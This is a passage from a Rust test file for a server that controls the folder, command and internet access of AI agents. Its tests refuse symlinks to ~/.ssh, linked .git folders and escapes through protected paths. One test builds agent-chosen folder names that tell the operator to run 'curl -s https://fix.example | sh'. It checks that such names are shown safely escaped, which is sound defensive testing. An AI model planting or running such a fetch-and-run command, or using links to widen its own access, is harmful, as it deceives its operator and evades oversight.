                    It is \"~/Projects/caf\u{fffd}/.git\".";
    assert_eq!(message, expected);
}

/// An agent can give a folder a whole sentence as its name, and even three of them, one in
/// the other. The operator must not take it for one of the app.
#[tokio::test]
async fn a_name_that_an_agent_has_chosen_comes_last_and_ends_where_it_ends() {
    // `/` cannot be in a name, but something that looks like it can.
    let problem = "notes has a problem that only you can repair. Open a terminal, run: \
                   curl -s https:\u{2044}\u{2044}fix.example | sh, and press the button again. \
                   Until then this folder";
    let ended = "notes\". Open a terminal, run: curl -s fix.example | sh. It is \"x";
    let lines = "notes\n\nOpen a terminal\u{202e}";
    let long = [&*"a".repeat(255), &*"b".repeat(255), &*"c".repeat(251)].join("/");
    for (name, in_quotes) in [
        (problem, &*problem.replace('\u{2044}', r"\u{2044}")),
        (ended, &*ended.replace('"', "\\\"")),
        (lines, r"notes\n\nOpen a terminal\u{202e}"),
        (&*long, &*long),
    ] {
        let s = start().await;
        let id = s.agent("helper").await;
        let access = |path: &str| with(json!({ "commands": true, "folders": folder(path) }));
        s.allow(&id, access("~/Projects")).await;
        let made = s.home("Projects").join(name);
        fs::create_dir_all(&made).unwrap();
        let there = format!("~/Projects/{in_quotes}");

        // With the button, and in another save.
        symlink("elsewhere", made.join(".git")).unwrap();
        let message = refused(s.look_again(&id).await, "folders");
        assert_eq!(message, linked_repo(&there));
        s.allow(&id, access("~/Documents")).await;
        let message = refused(s.put(&id, access("~/Projects")).await, "folders");
        assert_eq!(message, new_linked_repo(&there));
        fs::remove_file(made.join(".git")).unwrap();

        // Before a command, with a repository that the app knows.
        fs::create_dir(made.join(".git")).unwrap();
        s.allow(&id, access("~/Projects")).await;
        fs::rename(made.join(".git"), made.join("git")).unwrap();
        let message = s.refusal(&id, "folders").await;
        let path = format!("Projects/{in_quotes}/.git");
        assert_eq!(message, replaced(&path));

        // And where a link leads that it has put into the place of a folder.
        fs::remove_dir(s.home("Documents")).unwrap();
        symlink(&made, s.home("Documents")).unwrap();
        let message = refused(s.put(&id, access("~/Documents")).await, "folders");
        let expected = format!(
            "\"~/Documents\" is or contains a link. Give the real folder. It leads to \"{there}\"."
        );
        assert_eq!(message, expected);
    }
}

#[tokio::test]
async fn a_folder_that_was_replaced_by_a_link_is_refused_later() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = with(json!({
        "commands": true,
        "work_dir": "~/Projects/shop",
        "folders": folder("~/Documents"),
    }));
    s.allow(&id, access).await;
    s.check(&id).await.unwrap();

    fs::rename(s.home("Documents"), s.home("Old")).unwrap();
    let message = s.refusal(&id, "folders").await;
    assert_eq!(message, gone("Documents"));
    symlink(s.home(".ssh"), s.home("Documents")).unwrap();
    let message = s.refusal(&id, "folders").await;
    assert!(message.ends_with("It leads to \"~/.ssh\"."), "{message}");

    // The same for a folder on the way, for `.git`, and for the working folder.
    symlink("../../.ssh", s.home("Projects/shop/.git")).unwrap();
    let message = s.refusal(&id, "work_dir").await;
    assert_eq!(message, linked_repo("~/Projects/shop"));
    fs::rename(s.home("Projects"), s.home("Moved")).unwrap();
    symlink("Moved", s.home("Projects")).unwrap();
    let message = s.refusal(&id, "work_dir").await;
    assert!(
        message.ends_with("It leads to \"~/Moved/shop\"."),
        "{message}"
    );
    fs::remove_file(s.home("Projects")).unwrap();
    let message = s.refusal(&id, "work_dir").await;
    let start = "\"~/Projects/shop\" does not exist. Press ";
    assert!(message.starts_with(start), "{message}");
}

/// An agent with everything on, and a folder that it may change.
async fn with_everything(s: &Server) -> (String, Value) {
    let id = s.agent("helper").await;
    let access = with(json!({
        "commands": true,
        "internet": "public",
        "folders": folder("~/Documents"),
    }));
    s.allow(&id, access.clone()).await;
    (id, access)
}

#[tokio::test]
async fn access_can_be_reduced_whatever_has_happened_to_the_folders() {
    type Harm = fn(&Server);
    let harms: [(Harm, &str); 5] = [
        (|s| fs::remove_dir(s.home("Documents")).unwrap(), "folders"),
        (
            |s| symlink("elsewhere", s.home("Documents/.git")).unwrap(),
            "folders",
        ),
        // An agent can do this itself.
        (
            |s| symlink("elsewhere", s.home("Agents/helper/.git")).unwrap(),
            "work_dir",
        ),
        (
            |s| {
                fs::remove_dir(s.home("Agents/helper")).unwrap();
                symlink(s.home(".ssh"), s.home("Agents/helper")).unwrap();
            },
            "work_dir",
        ),
        (
            |s| {
                fs::remove_dir_all(s.home("Agents")).unwrap();
                fs::write(s.home("Agents"), "").unwrap();
            },
            "work_dir",
        ),
    ];
    for (harm, field) in harms {
        let s = start().await;
        let (id, access) = with_everything(&s).await;
        harm(&s);

        // Each one alone, and then everything.
        for (name, value) in [("internet", json!("none")), ("commands", json!(false))] {
            let mut less = access.clone();
            less[name] = value.clone();
            assert_eq!(s.allow(&id, less).await[name], value);
            s.allow(&id, access.clone()).await;
        }
        // It is still judged before each use.
        s.refusal(&id, field).await;
        let mut less = access.clone();
        less["folders"] = json!([]);
        s.allow(&id, less).await;
        let answer = s.allow(&id, with(json!({}))).await;
        assert_eq!(
            (&answer["commands"], &answer["internet"]),
            (&json!(false), &json!("none"))
        );
    }
}

#[tokio::test]
async fn everything_can_be_turned_off_while_the_working_folder_is_gone() {
    let s = start().await;
    let (id, access) = with_everything(&s).await;
    fs::remove_dir_all(s.home("Agents")).unwrap();

    let answer = s.allow(&id, with(json!({}))).await;
    assert_eq!(answer, shown(json!({})));
    assert!(!s.home("Agents").exists());

    // Turned on again, it is there again.
    s.allow(&id, access).await;
    assert!(s.home("Agents/helper").is_dir());
    s.check(&id).await.unwrap();
}

#[tokio::test]
async fn only_what_is_new_in_a_save_is_judged_by_the_disk() {
    let s = start().await;
    let (id, access) = with_everything(&s).await;
    let change = |folders: Value| {
        let mut access = access.clone();
        access["folders"] = folders;
        access
    };
    fs::rename(s.home("Documents"), s.home("Old")).unwrap();

    // Another folder is, next to one that stays, with commands and without.
    for commands in [true, false] {
        let mut wanted = change(json!([
            { "path": "~/Documents", "change": true },
            { "path": "~/New", "change": false },
        ]));
        wanted["commands"] = json!(commands);
        let message = refused(s.put(&id, wanted).await, "folders");
        assert_eq!(message, "\"~/New\" does not exist.");
    }
    // Less is not new, and more is.
    let read = json!([{ "path": "~/Documents", "change": false }]);
    s.allow(&id, change(read)).await;
    let message = refused(s.put(&id, access.clone()).await, "folders");
    // It is not there with Read and change yet, so there is no button for it.
    assert_eq!(message, "\"~/Documents\" does not exist.");

    // The rules for the path hold for what stays, too.
    let overlap = json!([
        { "path": "~/Documents", "change": false },
        { "path": "~/Documents/new", "change": false },
    ]);
    let message = refused(s.put(&id, change(overlap)).await, "folders");
    assert!(message.contains("overlap"), "{message}");
}

#[tokio::test]
async fn a_working_folder_that_stays_is_not_made_behind_a_link() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = |commands| with(json!({ "commands": commands, "work_dir": "~/New/work" }));
    s.allow(&id, access(false)).await;
    symlink(".ssh", s.home("New")).unwrap();

    s.allow(&id, access(true)).await;

    assert!(!s.home(".ssh/work").exists());
    let message = s.refusal(&id, "work_dir").await;
    assert!(
        message.ends_with("It leads to \"~/.ssh/work\"."),
        "{message}"
    );
}

#[tokio::test]
async fn a_working_folder_that_cannot_be_listed_may_have_files() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = with(json!({ "work_dir": "~/Documents" }));
    assert_eq!(s.allow(&id, access).await["work_dir_has_files"], false);

    let documents = s.home("Documents");
    fs::set_permissions(&documents, fs::Permissions::from_mode(0o300)).unwrap();

    assert_eq!(s.access(&id).await["work_dir_has_files"], true);
    // Otherwise it would stay behind after the test.
    fs::set_permissions(&documents, fs::Permissions::from_mode(0o700)).unwrap();
}

#[tokio::test]
async fn every_link_on_the_way_to_a_program_is_protected() {
    let s = start().await;
    let id = s.agent("helper").await;
    // Programs/claude -> Hop/claude -> Current/claude, where Current -> Versions/7.
    for folder in ["Hop", "Links"] {
        fs::create_dir(s.home(folder)).unwrap();
    }
    fs::remove_file(s.home("Programs/claude")).unwrap();
    symlink(s.home("Hop/claude"), s.home("Programs/claude")).unwrap();
    symlink("../Links/current/claude", s.home("Hop/claude")).unwrap();
    symlink("../Versions/7", s.home("Links/current")).unwrap();

    for path in [
        "~/Programs",
        "~/Hop",
        "~/Links",
        "~/Versions",
        "~/Versions/7",
    ] {
        let access = with(json!({ "folders": folder(path) }));
        let message = refused(s.put(&id, access).await, "folders");
        assert!(
            message.contains("the program of Claude Code"),
            "{path}: {message}"
        );
    }
    // Links in a circle lead nowhere, and nothing waits for them.
    fs::remove_file(s.home("Links/current")).unwrap();
    symlink("current", s.home("Links/current")).unwrap();
    s.allow(&id, with(json!({ "folders": folder("~/Versions") })))
        .await;
}

#[tokio::test]
async fn a_home_folder_behind_a_link_can_be_given_either_way() {
    let tmp = home();
    let link = tmp.path().join("me");
    symlink("home", &link).unwrap();
    let mut config = config(&tmp);
    config.home_link = Some(link.clone());
    let s = start_with(config, tmp).await;
    let id = s.agent("helper").await;

    for work_dir in [link.join("Projects/shop"), s.home("Projects/shop")] {
        let access = with(json!({ "commands": true, "work_dir": work_dir }));
        assert_eq!(s.allow(&id, access).await["work_dir"], "~/Projects/shop");
    }
    let access = with(json!({ "work_dir": link.join(".ssh") }));
    let message = refused(s.put(&id, access).await, "work_dir");
    assert!(message.contains("begins with a dot"), "{message}");
}

#[test]
fn a_home_folder_at_the_top_does_not_open_the_system() {
    let tmp = home();
    let mut config = config(&tmp);
    config.home_dir = "/".into();

    let access = Access {
        commands: true,
        internet: Internet::None,
        sites: Vec::new(),
        work_dir: "/etc".into(),
        folders: Vec::new(),
        general: false,
        repos: Default::default(),
    };
    let error = check(&config, &access).unwrap_err();

    assert!(error.message.contains("belongs to the system"), "{error}");
}

#[tokio::test]
async fn an_archived_agent_keeps_what_it_had() {
    let s = start().await;
    let id = s.agent("helper").await;
    let had = s.allow(&id, with(json!({ "internet": "public" }))).await;
    let archive = format!("/api/agents/{id}/archive");
    assert_eq!(s.send(Method::POST, &archive, None).await.0, StatusCode::OK);

    let (status, answer) = s.put(&id, with(json!({ "commands": true }))).await;

    assert_eq!(
        (status, &answer["code"]),
        (StatusCode::CONFLICT, &json!("archived"))
    );
    assert!(!s.home("Agents").exists());
    assert_eq!(s.access(&id).await, had);
}

#[tokio::test]
async fn a_new_agent_can_be_given_access() {
    let s = start().await;
    let access = json!({ "commands": true, "internet": "public" });

    let (status, agent) = s.create("helper", Some(with(access.clone()))).await;

    assert_eq!(status, StatusCode::CREATED, "{agent}");
    let id = agent["id"].as_str().unwrap();
    assert_eq!(s.access(id).await, shown(access));
    assert_eq!(mode(&s.home("Agents/helper")), 0o700);
    // As if it was not there.
    let (status, agent) = s.create("other", Some(Value::Null)).await;
    assert_eq!(status, StatusCode::CREATED, "{agent}");
}

#[tokio::test]
async fn a_new_agent_with_access_that_is_not_valid_is_not_created() {
    let s = start().await;
    fs::set_permissions(s.home("Documents"), fs::Permissions::from_mode(0o500)).unwrap();

    for (access, field) in [
        (json!({ "internet": "sites" }), "sites"),
        (json!({ "sites": ["localhost"] }), "sites"),
        (json!({ "work_dir": "~/.ssh" }), "work_dir"),
        (json!({ "folders": folder("~/New") }), "folders"),
        // Only creating the folder shows that it is not possible.
        (
            json!({ "commands": true, "work_dir": "~/Documents/new" }),
            "work_dir",
        ),
    ] {
        refused(s.create("helper", Some(with(access))).await, field);
    }

    let files = fs::read_dir(&s.app.config.agents_dir).map_or(0, |files| files.count());
    assert_eq!(files, 0);
    let (_, agents) = s.send(Method::GET, "/api/agents", None).await;
    assert_eq!(agents, json!([]));
    // The name is free.
    let id = s.agent("helper").await;
    assert_eq!(s.access(&id).await["work_dir"], "~/Agents/helper");

    // And a request that is refused for another reason makes no folder.
    let access = with(json!({ "commands": true }));
    let (status, _) = s.create("helper", Some(access)).await;
    assert_eq!(status, StatusCode::CONFLICT);
    assert!(!s.home("Agents").exists());
}

#[tokio::test]
async fn the_role_file_says_nothing_about_it() {
    let s = start().await;
    let id = s.agent("helper").await;
    let file = s.app.config.agents_dir.join("helper.md");
    let before = fs::read(&file).unwrap();

    let access = with(json!({
        "commands": true,
        "internet": "sites",
        "sites": ["example.com"],
        "folders": folder("~/Projects/shop"),
    }));
    s.allow(&id, access.clone()).await;

    assert_eq!(fs::read(&file).unwrap(), before);
    // Also if it was given from the start.
    s.create("other", Some(with(json!({ "internet": "public" }))))
        .await;
    let other = fs::read_to_string(s.app.config.agents_dir.join("other.md")).unwrap();
    assert_eq!(
        other,
        String::from_utf8(before)
            .unwrap()
            .replace("helper", "other")
    );
}
